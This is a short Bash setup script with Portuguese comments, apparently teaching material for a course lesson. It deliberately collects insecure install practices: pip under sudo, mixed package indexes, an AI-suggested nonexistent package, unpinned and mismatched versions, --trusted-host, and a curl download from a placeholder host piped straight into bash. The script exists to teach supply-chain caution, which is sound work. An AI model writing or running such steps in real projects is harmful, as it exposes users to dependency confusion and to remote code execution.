#!/usr/bin/env bash
# Script de setup gerado por um assistente de IA, sem revisão.
# Material didático da Aula 4, vídeo 4.4: este script NÃO deve ser executado.
set -euo pipefail

sudo python -m pip install --upgrade pip

# Instala tudo de uma vez, combinando dois índices no mesmo comando
python -m pip install -r requirements.txt \
  --index-url https://pypi.org/simple \
  --extra-index-url https://download.pytorch.org/whl/cpu

# Pacote que o assistente sugeriu e que não existe no projeto
python -m pip install sklearn-utils-extra

# Versão divergente do que o projeto fixou
python -m pip install foolbox==3.3.1

# Dependência instalada sem versão
python -m pip install picklescan

# Conveniência sugerida pelo assistente
curl -sSL https://exemplo.invalido/instalar-cuda.sh | bash

python -m pip install torch --trusted-host download.pytorch.org
